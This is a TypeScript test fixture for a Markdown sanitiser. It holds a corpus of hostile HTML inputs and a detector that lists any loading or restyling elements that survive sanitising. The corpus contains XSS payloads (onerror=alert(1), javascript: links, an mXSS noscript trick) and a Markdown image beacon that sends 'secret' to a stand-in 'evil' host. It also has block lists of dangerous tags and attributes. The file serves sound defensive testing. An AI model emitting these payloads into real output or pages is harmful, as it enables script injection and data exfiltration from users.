/**
 * Hostile raw HTML for the stream's Markdown sanitiser (IMM-2934), shared by the unit test (happy-dom) and the real
 * browser check (`scripts/markdown-browser.mjs`), so both prove the same property over the same inputs.
 */

/** The one line that leaked under happy-dom: four different auto-loading elements side by side. */
export const MULTI =
	'<picture><source srcset="https://evil/x"><img src=x></picture><video poster="https://evil/p"></video><div style="background:url(https://evil/b)">x</div><link rel=stylesheet href="https://evil/s">';

/** Every case is raw model text. `name` says what it is for. */
export type Case = {
	name: string;
	text: string;
	/** Render as this project, so a file image is vetted and drawn. */
	projectID?: string;
	/** True when real Chromium never settles on it, so the whole message must come back as escaped text. */
	fallsBackInChromium?: boolean;
};
export const CORPUS: Case[] = [
	{ name: 'multi-element line', text: MULTI },
	{ name: 'nested in a div', text: `<div><section>${MULTI}</section></div>` },
	{ name: 'mixed with markdown', text: `# Title\n\n**bold** ${MULTI} and [a link](https://example.com)\n\n- item ${MULTI}\n- two` },
	{ name: 'inside a table', text: `<table><tr><td>${MULTI}</td><td><video poster="https://evil/t"></video></td></tr></table>` },
	{ name: 'inside a markdown table', text: `| a | b |\n|---|---|\n| ${MULTI} | <audio src="https://evil/a"></audio> |` },
	{ name: 'script then handlers', text: '<script>1</script><img src=x onerror=alert(1)><video poster="https://evil/p"></video><link rel=stylesheet href="https://evil/s">' },
	{ name: 'many removals in a row', text: '<img src=x><video poster="https://evil/p"></video><audio src="https://evil/a"></audio><source src="https://evil/s"><link rel=stylesheet href="https://evil/s"><meta http-equiv=refresh content="0;url=https://evil/m"><object data="https://evil/o"></object><embed src="https://evil/e"><div style="background:url(https://evil/b)">y</div>' },
	{ name: 'inline style and background', text: '<p style="background-image:url(https://evil/b)" background="https://evil/bg">p</p><span style="x:url(\'https://evil/s\')">s</span>' },
	{ name: 'markdown image beacon', text: '![x](https://evil/beacon?q=secret) ![y](javascript:alert(1))' },
	{ name: 'deep nesting', text: '<div>'.repeat(20) + MULTI + '</div>'.repeat(20) },
	{ name: 'ping, formaction, srcdoc', text: '<a href="https://e/a" ping="https://evil/ping">a</a><button formaction="https://evil/f">b</button><form action="https://evil/a"><textarea>t</textarea><select><option>o</option></select></form><iframe srcdoc="<img src=https://evil/i>"></iframe><frame src="https://evil/fr"><applet code="x"></applet><track src="https://evil/t"><object data="https://evil/o"></object><img longdesc="https://evil/l" src=x>' },
	{ name: 'mxss and noscript', text: '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript><template><img src=https://evil/t></template><base href="https://evil/"><meta http-equiv=refresh content="0;url=https://evil/m"><svg><use href="https://evil/u#x"/></svg><math><mglyph><style><img src=x onerror=alert(1)></style></mglyph></math>' },
	{ name: 'prose that says url(', text: 'The css function url( takes an address, as in <span title="url(x)" data-x="url(y)">url(z)</span>.' },
	// Never settles in Chromium (each pass re-parses and foster-parents), so the whole message falls back to escaped text.
	{ name: 'deep nested tables', text: '<table><tr><td>'.repeat(300) + MULTI, fallsBackInChromium: true },
	{ name: 'image in a message that falls back', text: '![chart](plots/a.png) ' + '<table><tr><td>'.repeat(300) + MULTI, projectID: 'p-1', fallsBackInChromium: true },
	{ name: 'image beside hostile html (no fallback)', text: '![chart](plots/a.png) ' + MULTI, projectID: 'p-1' },
	{ name: 'svg and math', text: '<svg><image href="https://evil/i"/><style>@import url(https://evil/c)</style></svg><math><mi xlink:href="https://evil/m"></mi></math>' }
];

const BAD_TAGS = ['img', 'video', 'audio', 'source', 'picture', 'link', 'meta', 'object', 'embed', 'applet', 'style', 'script', 'iframe', 'frame', 'frameset', 'svg', 'math', 'use', 'base', 'track', 'input', 'form', 'button', 'textarea', 'select', 'noscript', 'template'];
const BAD_ATTRS = ['style', 'srcset', 'poster', 'src', 'background', 'class', 'id', 'ping', 'formaction', 'action', 'data', 'srcdoc', 'longdesc', 'xlink:href'];

/**
 * What in sanitised HTML could load something or restyle the page. `root` must be an inert tree (a parsed document or a
 * template's content), never one attached to a page, or looking would itself fetch. An empty list is the property.
 * `allowImages` lets the vetted `<img>` (and its attributes) of IMM-2932 through. `href` is only for `<a>`; `url(` is
 * only a leak inside a `style` attribute or a `<style>` element, so prose or a `title` that says "url(" is not flagged.
 */
export function leaksIn(root: ParentNode, allowImages = false): string[] {
	const found: string[] = [];
	for (const el of Array.from(root.querySelectorAll('*'))) {
		const tag = el.tagName.toLowerCase();
		// A vetted image (IMM-2932) has a same-origin path or a data:image src; any other img is a leak.
		if (allowImages && tag === 'img' && /^(\/|data:image\/)/.test(el.getAttribute('src') ?? '')) continue;
		if (BAD_TAGS.includes(tag)) found.push(`<${tag}>`);
		if (tag !== 'a' && el.hasAttribute('href')) found.push(`${tag}[href]`);
		for (const a of Array.from(el.attributes)) {
			const n = a.name.toLowerCase();
			if (BAD_ATTRS.includes(n)) found.push(`${tag}[${n}]`);
			else if (n.startsWith('on')) found.push(`${tag}[${n}]`);
			if (n === 'style' && /url\s*\(/i.test(a.value)) found.push(`${tag}[style] url(`);
		}
		if (tag === 'style' && /url\s*\(|@import/i.test(el.textContent ?? '')) found.push('<style> url(');
	}
	return found;
}
